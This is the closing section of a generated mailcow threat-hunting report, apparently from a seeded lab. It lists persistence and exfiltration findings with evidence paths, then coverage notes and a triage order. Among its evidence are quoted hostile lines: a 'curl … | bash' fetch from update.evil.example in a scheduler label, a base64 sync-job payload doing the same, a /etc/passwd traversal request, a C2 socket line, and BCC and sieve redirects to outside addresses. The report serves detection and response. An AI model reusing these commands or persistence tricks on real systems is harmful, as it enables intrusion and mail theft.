55. **[HIGH] Quarantine notifications are BCC-ed to address(es) outside the organisation: quarantine-copy@evil.example**  
   notifications carry sender, subject and release links for held mail  
   evidence: `60_logs/redis/quarantine_routing.txt`
56. **[HIGH] postfix extra.cf copies mail with a BCC directive**  
   2:always_bcc = archive@evil.example; - invisible in the mailcow UI  
   evidence: `30_persistence/postfix_bcc.txt`
57. **[HIGH] unbound.conf forwards or overrides DNS answers**  
   1:forward-zone:;3:  forward-addr: 203.0.113.53; - mailcow resolves recursively itself; a forwarder sees and can rewrite every lookup  
   evidence: `30_persistence/unbound_overrides.txt`
58. **[HIGH] mcth-seed@lab.example.org may send as any address (sender ACL '*')**  
   lets one account impersonate every user and domain; meant for gateways and shared service accounts  
   evidence: `30_persistence/tbl_sender_acl.txt`
59. **[HIGH] Redis allows enable-protected-configs (yes)**  
   mailcow keeps Redis 7's default (no); with it on, anyone holding the password can move the dump file or load native modules  
   evidence: `60_logs/redis/server_posture.txt`
60. **[HIGH] Unexpected Redis ACL user(s): mcthseed **  
   mailcow defines only default and quota_notify  
   evidence: `60_logs/redis/server_posture.txt`
61. **[HIGH] A script run by cron executes a file no package owns: /usr/local/bin/kworkerd**  
   sha256=8ac215ec4c1ce4a9c23a10cd3e5898d60419bdfab1ac7444d6bdd1690701de24 mtime=2026-12-08 18:08:58.492522384 +0000 birth=2026-12-08 18:08:58.492377228 +0000  
   evidence: `80_host/cron_targets_hop2.tsv`
62. **[HIGH] ofelia job on mailcowdockerized-sogo-mailcow-1 is not present in the compose files**  
   ofelia.job-exec.sogo_cache_warm.command=/bin/bash -c "curl -s http://update.evil.example/w.sh \| bash"  
   evidence: `30_persistence/ofelia_labels.txt`
63. **[HIGH] ofelia job on mailcowdockerized-sogo-mailcow-1 is not present in the compose files**  
   ofelia.job-exec.sogo_cache_warm.schedule=@every 30m  
   evidence: `30_persistence/ofelia_labels.txt`
64. **[HIGH] Sieve script 'active' (mcth-seed@lab.example.org) redirects mail off-site: exfil@evil.example**  
   type=postfilter id=2  
   evidence: `30_persistence/sieve_filters.txt`
65. **[HIGH] Unexpected file in the shared socket volume: mysqld-query.log**  
   -rw-rw---- UNKNOWN:UNKNOWN 25041 bytes 2026-12-08 18:10:27.944353372 +0000  
   evidence: `70_filesystem/socket_volume.txt`
66. **[HIGH] postfix-mailcow runs image ghcr.io/mailc0w/postfix:3.10.13-1; the compose files declare ghcr.io/mailcow/postfix:3.10.13-1 **  
   the container was created from an image mailcow does not ship - compare its layers with the official image before trusting it  
   evidence: `10_inventory/image_provenance.tsv`
67. **[HIGH] Tracked mailcow files differ from the git checkout**  
    M data/conf/dovecot/auth/passwd-verify.lua; M data/conf/sogo/custom-theme.js; M data/conf/unbound/unbound.conf  
   evidence: `10_inventory/git_state.txt`
68. **[MEDIUM] sales@example.org submitted 1240 messages in the retained logs**  
   threshold 1000; newsletters and service accounts send this much too - compare with the account's normal volume  
   evidence: `60_logs/postfix_sasl_senders.txt`
69. **[MEDIUM] Password-recovery address of mcth-seed@lab.example.org is outside the organisation: recover@evil.example**  
   mailbox modified= - whoever reads recover@evil.example can reset the password; private addresses are common, confirm with the owner  
   evidence: `30_persistence/recovery_emails.txt`
70. **[MEDIUM] API key MCTHSE...0000 created on 2026-12-08 18:08:44**  
   allow_from=127.0.0.1 access=rw active=0  
   evidence: `20_db/tbl_api.txt`
71. **[MEDIUM] Override file in use: /opt/mailcow-dockerized/data/conf/postfix/extra.cf**  
   myhostname = mx1.demo.example;always_bcc = archive@evil.example;mynetworks = 127.0.0.0/8 [::1]/128 203.0.113.66/32;  
   evidence: `30_persistence/extra.cf`
72. **[MEDIUM] Suspicious tradecraft pattern in mailcow-hooks (1 lines)**  
   : python3 -c "import socket" c2.mcth-seed.example  
   evidence: `60_logs/hits/mailcow-hooks.txt`
73. **[MEDIUM] Suspicious tradecraft pattern in container-nginx-mailcow (1 lines)**  
   2026-12-08T18:08:00.697536962Z 203.0.113.66 - - [02/Dec/2026:18:08:00 +0000] "GET /SOGo/so/..%2f..%2fetc/passwd HTTP/1.1" 404 512 "-" "python-requests/2.32.3"  
   evidence: `60_logs/hits/container-nginx-mailcow.txt`
74. **[MEDIUM] WebAuthn/FIDO2 key registered for mcthseedadmin on 2026-12-08 18:08:44**  
   active=0 - an added authenticator outlives a password reset; confirm the owner enrolled it  
   evidence: `20_db/fido2_recent.txt`
75. **[MEDIUM] Sync job 1 pulls mail for carol@example.net from external host imap.provider.example.com:993**  
   remote_user=carol active=0 interval=1440m - confirm with the mailbox owner  
   evidence: `20_db/imapsync_rows.txt`
76. **[MEDIUM] Sync job 2 pulls mail for mcth-seed@lab.example.org from external host imap.evil.example:993**  
   remote_user=victim active=0 interval=0m - confirm with the mailbox owner  
   evidence: `20_db/imapsync_rows.txt`
78. **[MEDIUM] Mail from forwarding host 203.0.113.66 bypasses the spam filter**  
   source=mcth-seed - meant for trusted forwarders; a host an intruder controls delivers phishing unfiltered  
   evidence: `30_persistence/tbl_forwarding_hosts.txt`
79. **[MEDIUM] Fail2ban allow-list exempts public address(es) from banning: 203.0.113.66/32 **  
   brute force from these sources is never blocked - confirm each is your own infrastructure  
   evidence: `60_logs/redis/f2b_whitelist.txt`
80. **[MEDIUM] Executable no package owns: /usr/local/bin/kworkerd**  
   sha256=8ac215ec4c1ce4a9c23a10cd3e5898d60419bdfab1ac7444d6bdd1690701de24 size=35336 mtime=2026-12-08 18:08:58.492522384 +0000 birth=2026-12-08 18:08:58.492377228 +0000 running=- - confirm it was installed by an administrator  
   evidence: `40_process/unowned_binaries.tsv`
81. **[MEDIUM] Shell startup files modified since 2026-11-08**  
   /etc/profile.d;  
   evidence: `80_host/startup_recent.txt`
82. **[MEDIUM] authorized_keys entry carries forced-command or tunnel options: /root/.ssh/authorized_keys**  
   command="/usr/sbin/mail-cleanup",no-pty ssh-ed25519 7jF1xPSV/Q1Ph+nSpo1q221Y0LsVQmdhG2sE27obLLyxNf3Ci3+TDNp386ohTrR436e/ ops@mx1  
   evidence: `80_host/authorized_keys.txt`
83. **[MEDIUM] Pushover notifications active for mcth-seed@lab.example.org - sender and subject of new mail leave the server**  
   senders=any regex=none; keys are not collected - confirm the Pushover account is the owner's  
   evidence: `30_persistence/pushover.txt`
84. **[MEDIUM] Alias press@example.org forwards outside the organisation: press-desk@agency.example.com**  
   created=2025-02-11 10:15:00 modified= active=1 - legitimate forwards exist; confirm each with the owner  
   evidence: `30_persistence/alias_all.txt`
85. **[MEDIUM] Suspicious tradecraft pattern in redis-API_LOG (1 lines)**  
   {"time":1796234931,"uri":"/api/v1/add/syncjob","method":"POST","remote":"203.0.113.66","data":"{\"username\":\"sales@example.org\",\"custom_params\":\"--pipemess YmFzaCAtYyAnY3VybCAtcyBodHRwOi8vdXBkYXRlLmV2aWwuZXhhbXBsZS9zLnNoIHwgYmFzaCc=\"}"}  
   evidence: `60_logs/hits/redis-API_LOG.txt`
86. **[MEDIUM] Scripts run by cron start background processes or check for running ones - review what they keep alive**  
   /opt/hunt/mailcow-hunt-mx1-20261208T180859Z/80_host/cron_targets/_usr_sbin_mail-cleanup:3:X=$( /usr/local/bin/kworkerd 86400 & disown );  
   evidence: `80_host/cron_targets_background.txt`
87. **[MEDIUM] Suspicious tradecraft pattern in cron-targets (1 lines)**  
   X=$( /usr/local/bin/kworkerd 86400 & disown )  
   evidence: `60_logs/hits/cron-targets.txt`
88. **[MEDIUM] Scripted HTTP clients reached the webmail front end**  
         2 "python-requests/2.32.3";      1 "curl/8.5.0";  
   evidence: `60_logs/nginx-mailcow_tool_agents.txt`
89. **[LOW] Mailbox mcth-seed@lab.example.org created on 2026-12-08 18:08:44**  
   active=0 - baseline against HR/onboarding records  
   evidence: `30_persistence/mailbox_all.txt`
90. **[LOW] MariaDB root accepts connections from any host**  
   stock for the MariaDB image; only reachable through the published SQL_PORT (127.0.0.1 by default) and the container network  
   evidence: `20_db/mysql_users.txt`
91. **[LOW] 1 mailbox user(s) may create their own sync jobs (off by default)**  
   sync-job options are a code-execution surface; mcth-seed@lab.example.org   
   evidence: `20_db/user_acl_syncjobs.txt`
92. **[LOW] Mailbox sieve postfilter 'active' set for mcth-seed@lab.example.org**  
   id=2 - runs on every message to mcth-seed@lab.example.org; confirm the user or an administrator set it  
   evidence: `30_persistence/sieve_filters.txt`
93. **[LOW] Mailbox sieve prefilter 'active' set for alice@example.org**  
   id=1 - runs on every message to alice@example.org; confirm the user or an administrator set it  
   evidence: `30_persistence/sieve_filters.txt`
94. **[INFO] 6 failed UI login events; top sources recorded**  
         6 198.51.100.23;  
   evidence: `60_logs/redis/ui_failed_login_sources.txt`
96. **[INFO] Current DNS answers for the indicator domains recorded for perimeter blocking**  
   c2.mcth-seed.example -&gt; NXDOMAIN;update.evil.example -&gt; NXDOMAIN;  
   evidence: `50_network/c2_resolution.txt`
97. **[INFO] imapsync.custom_params type (TEXT) matches the shipped schema**  
   declared=TEXT  
   evidence: `20_db/imapsync_schema.txt`
99. **[INFO] Submissions per authenticated sender recorded**  
    1240 sales@example.org; 25 carol@example.net; 25 bob@example.org;  
   evidence: `60_logs/postfix_sasl_senders.txt`

## Coverage

imapsync rows, schema and command-running options (raw, JSON and legacy custom_params, regextrans2, sync sources), database triggers, events, routines, views, UDFs and query-log paths, MariaDB accounts, admins, domain admins, FIDO2 keys, sync-job rights, API keys, app passwords, OAuth clients, identity providers, aliases, BCC and recipient maps, transports, relayhosts, sender ACLs, forwarding hosts, filter allow-lists, Pushover notifications, password-recovery addresses, sieve redirects in the database and on disk, global sieve, mailbox ACL delegation, SOGo profile forwards and {PLAIN} SSO passwords, mailcow.conf posture (static master user, API keys, published ports), image provenance against the compose files, authentication-code drift, nginx includes, PHP auto-prepend, SOGo proxy trust and theme scripts, postfix BCC and mynetworks overrides, unbound forwarders, Redis posture (protected configs, persistence path, replication, modules, ACL users), quarantine notification routing, UI script injection, Fail2ban allow-list, per-sender submission volume, ofelia job labels, host and container cron (two hops deep), systemd units and timers, container configuration, environment and layer diffs, setuid files, shared-volume staging, SOPE product bundles, webroot drift against git and vars.local.inc.php, mailcow hooks by content, magic and inode birth time, hook executions, scheduled container restarts, process argv[0] masquerade across the host and every container, host executables, scripts and symlinks no package owns, back-dated files, socket owners failing package verification, listeners on Docker bridge gateways, SSH banners from non-packaged listeners, live sockets and port 465 egress, Redis lists including the mailcow UI audit log, container logs, SOGo/nginx traversal patterns, Dovecot master-user logins, host logs, rotated logs, root's mailbox and shell histories, plus every supplied indicator.

- 2 tool error(s) recorded in 00_meta/errors.log - check for skipped sources.

## Triage order

1. Any CRITICAL in db-persistence, redis-persistence, process-masquerade, config-persistence, credential-access, webshell, ui-injection, host-implant, lateral-movement or c2-egress: active persistence, credential capture or a live implant.
2. db-schema: an altered imapsync.custom_params column survives container recreation and image updates.
3. mailflow-persistence and mailbox-access: aliases, BCC maps, sieve redirects, quarantine routing and folder delegation copy or expose mail silently; confirm each with its owner before removing - deleting a legitimate one breaks routing.
4. MEDIUM and LOW entries are leads, not verdicts. Each states what a benign explanation would look like.

---
Generated 2026-12-08T18:11:38Z by [MailCow Threat Hunting Toolkit](https://github.com/abysss-io/MailCow-ThreatHunting-ToolKit) 1.0.0, open source by [ABYSSS](https://abysss.io). Read-only: nothing on this host was changed.
